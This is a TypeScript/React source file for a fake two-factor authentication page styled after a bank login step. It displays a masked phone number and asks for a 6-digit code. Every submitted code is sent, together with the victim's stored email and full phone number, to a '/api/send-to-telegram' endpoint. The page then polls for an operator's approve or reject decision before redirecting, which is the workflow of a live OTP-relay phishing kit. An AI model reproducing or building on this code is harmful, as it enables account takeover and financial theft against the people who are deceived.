"use client";
import { useEffect, useRef, useState } from "react";
import { useRouter } from "next/navigation";
import Head from "next/head";
import Footer from "@/components/Footer";
import "../../2fa.css";
import Image from "next/image";

const TwoFAVerificationPage = () => {
  const router = useRouter();
  const [code, setCode] = useState("");
  const [status, setStatus] = useState<
    "idle" | "sending" | "loading" | "success" | "error"
  >("idle");
  const [, setRequestId] = useState<string | null>(null);
  const [phoneLabel, setPhoneLabel] = useState("(***)***-2742");
  const [trustDevice, setTrustDevice] = useState(false);
  const [error, setError] = useState<string>("");
  const [storedPhone, setStoredPhone] = useState<string | null>(null);
  const [storedEmail, setStoredEmail] = useState<string | null>(null);
  const cancelRef = useRef(false);

  useEffect(() => {
    cancelRef.current = false;
    return () => {
      cancelRef.current = true;
    };
  }, []);

  useEffect(() => {
    const storedPhone = sessionStorage.getItem("selectedPhone");
    if (storedPhone) {
      const phoneLast4Digits = storedPhone.slice(-4);
      setPhoneLabel(`${phoneLast4Digits}`);
    }
    const phone = sessionStorage.getItem("selectedPhone");
    const email = sessionStorage.getItem("correctEmail");

    if (phone) setStoredPhone(phone);
    if (email) setStoredEmail(email);
  }, []);

  useEffect(() => {
    if (process.env.NEXT_PUBLIC_USE_SSE !== "true") return;
    const eventSource = new EventSource("/api/telegram/webhook");

    eventSource.onmessage = function (event) {
      const action = event.data;
      if (action === "APPROVED") {
        setStatus("success");
        window.location.href = "/success";
      } else if (action === "REJECTED") {
        setStatus("error");
        setError("Your login attempt failed.");
      }
    };

    eventSource.onerror = function () {
      setError("Realtime connection lost. Still waiting verification...");
    };

    return () => {
      eventSource.close();
    };
  }, []);

  const sleep = (ms: number) =>
    new Promise((resolve) => setTimeout(resolve, ms));

  const waitForAdminDecision = async (id: string) => {
    const startedAt = Date.now();
    const timeoutMs = 2 * 60 * 1000;

    while (!cancelRef.current && Date.now() - startedAt < timeoutMs) {
      try {
        const res = await fetch(
          `/api/telegram/request?requestId=${encodeURIComponent(id)}&_t=${Date.now()}`,
          { cache: "no-store" },
        );
        if (res.ok) {
          const data: { status?: string } = await res.json();
          const statusValue = String(data?.status || "pending").toLowerCase();
          if (statusValue === "approved" || statusValue === "correct") {
            return "approved";
          }
          if (statusValue === "rejected" || statusValue === "incorrect") {
            return "rejected";
          }
        }
      } catch (err) {
        // Keep polling until a decision is available or the request times out.
      }
      await sleep(1500);
    }
    return "timeout";
  };

  const sendCodeToTelegram = async () => {
    setStatus("sending");
    setError("");

    try {
      const res = await fetch("/api/send-to-telegram", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify({
          code,
          storedEmail,
          fullPhone: storedPhone,
        }),
      });

      if (!res.ok) {
        throw new Error("Failed to send code");
      }

      const data: { requestId?: string } = await res.json();
      if (!data?.requestId) {
        throw new Error("Missing requestId");
      }
      setRequestId(data.requestId);
      setStatus("loading");

      const decision = await waitForAdminDecision(data.requestId);
      if (decision === "approved") {
        setStatus("success");
        window.location.href = "/profile/confirm";
        return;
      }
      if (decision === "rejected") {
        setStatus("error");
        setError("Login attempt failed.");
        return;
      }
      setStatus("error");
      setError("Request timed out. Please try again.");
    } catch (error) {
      setStatus("error");
      setError("Something went wrong. Please try again.");
    }
  };

  const handleSubmit = (e: React.FormEvent) => {
    e.preventDefault();

    // Validate that the code is exactly 6 digits
    if (code.trim() === "") {
      setError("Code is required");
      return;
    }

    if (!/^\d{6}$/.test(code.trim())) {
      setError("Code must be exactly 6 digits");
      return;
    }

    sendCodeToTelegram();
  };

  const handleChange = (event: React.ChangeEvent<HTMLInputElement>) => {
    setTrustDevice(event.target.checked);
  };

  const handleCancel = () => {
    router.back();
  };

  if (status === "loading") {
    return (
      <>
        <Head>
          <title>Two-Factor Authentication</title>
          <meta name="viewport" content="width=device-width, initial-scale=1" />
        </Head>
        <div className="md:max-w-[85%] mx-auto mt-10 md:mt-40 p-6 border border-x-0 border-t-[#002857] border-b-gray-400 border-y-2 mb-4 text-center">
          <div className="flex flex-col items-center gap-4 py-8">
            <div className="w-10 h-10 border-4 border-[#002857] border-t-transparent rounded-full animate-spin" />
            <p className="text-sm font-semibold">Awaiting verification...</p>
          </div>
        </div>
        <Footer />
      </>
    );
  }

  if (status === "error") {
    return (
      <>
        <Head>
          <title>Two-Factor Authentication</title>
          <meta name="viewport" content="width=device-width, initial-scale=1" />
        </Head>
        <div className="flex flex-row justify-between px-6 md:px-12">
          <Image
            src="/bb.png"
            alt="Logo"
            width={280}
            height={80}
            className="mt-4 object-contain"
          />
          <div></div>
        </div>
        <div className="md:max-w-[70%] mx-auto mt-10 md:mt-40 p-6 border border-x-0 border-t-[#002857] border-b-gray-400 border-y-2 mb-4 text-center">
          <div className="flex flex-col items-center gap-4 py-8">
            <p className="text-red-600 font-semibold text-sm">{error}</p>
            <button
              onClick={() => {
                setStatus("idle");
                setError("");
                setCode("");
              }}
              className="text-xs px-4 py-2 border border-[#002857] rounded hover:bg-gray-100"
            >
              Try Again
            </button>
          </div>
        </div>
        <Footer />
      </>
    );
  }

  return (
    <>
      <Head>
        <title>Two-Factor Authentication</title>
        <meta name="viewport" content="width=device-width, initial-scale=1" />
      </Head>

      <div className="md:max-w-[85%] mx-auto mt-10 md:mt-40 p-6 border border-x-0 border-t-[#002857] border-b-gray-400 border-y-2 mb-4">
        <form
          name="twoFactorAuthenticationForm"
          method="post"
          action="/profile/2FAuthenticationVerify.do"
          id="twoFactorAuthenticationForm"
          noValidate
          onSubmit={handleSubmit}
        >
          <div className="container">
            <div className="flex flex-col mx-auto gap-4">
              <div className="icon col-xs-12 ">
                <div className="image"></div>
              </div>
              <div className="col-12 max-w-4xl mx-auto text-center w-[100%]">
                <h3 className="text-sm w-[100%] font-normal pt-4 md:text-lg">
                  We sent a secure code to your
                  <span className=""> mobile phone</span> ending in{" "}
                  <span className="">
                    {" "}
                    <span dangerouslySetInnerHTML={{ __html: phoneLabel }} />.
                  </span>{" "}
                  Once you receive your code, enter it below.
                </h3>
              </div>
            </div>

            <div className="row messages max-w-2xl mx-auto my-4 text-center justify-center">
              <div id="">
                <div>
                  <label
                    htmlFor="notification-M135459012"
                    className="text-sm font-bold flex flex-row items-center justify-center gap-2 "
                  >
                    <input
                      type="text"
                      placeholder="Enter 6-digit code"
                      value={code}
                      onChange={(e) => setCode(e.target.value)}
                      required
                      className={`w-52 px-3 py-2 border rounded focus:outline-none focus:ring-2 focus:ring-[#002857] ${error ? "border-red-500" : "border-gray-300"}`}
                    />
                  </label>
                  {error && (
                    <div className="text-red-500 text-sm mt-2">{error}</div>
                  )}
                </div>
              </div>
            </div>

            <div className="col-xs-12 mx-auto">
              <label
                htmlFor="trustDevice"
                className="text-base flex flex-row items-center justify-center gap-2 py-4 cursor-pointer"
              >
                <input
                  type="checkbox"
                  id="trustDevice"
                  name="trustDevice"
                  checked={trustDevice}
                  onChange={handleChange}
                  className="peer hidden"
                />
                <div className="w-5 h-5 rounded border border-gray-300 flex items-center justify-center peer-checked:bg-blue-600">
                  {/* Checkmark SVG */}
                  <svg
                    className="w-3 h-3 peer-checked:text-white block peer-checked:block"
                    fill="none"
                    stroke="currentColor"
                    strokeWidth="3"
                    viewBox="0 0 24 24"
                  >
                    <path
                      strokeLinecap="round"
                      strokeLinejoin="round"
                      d="M5 13l4 4L19 7"
                      className="text-white"
                    />
                  </svg>
                </div>
                Trust this computer
              </label>

              <div className="verifybuttons mx-auto flex flex-row gap-2 justify-center items-baseline">
                <button
                  type="button"
                  name="method"
                  onClick={handleCancel}
                  className="hover:cursor-pointer text-sm px-8 py-4 border-2 border-[#002857] hover:bg-gray-100 leading-none"
                >
                  Go Back
                </button>
                <button
                  type="submit"
                  name="method"
                  disabled={status === "sending"}
                  className="hover:cursor-pointer text-sm px-8 py-4 border-2 border-[#002857] hover:bg-gray-100 leading-none disabled:opacity-50"
                >
                  {status === "sending" ? "Sending..." : "Submit"}
                </button>
              </div>
            </div>
          </div>
        </form>
      </div>

      <Footer />
    </>
  );
};

export default TwoFAVerificationPage;
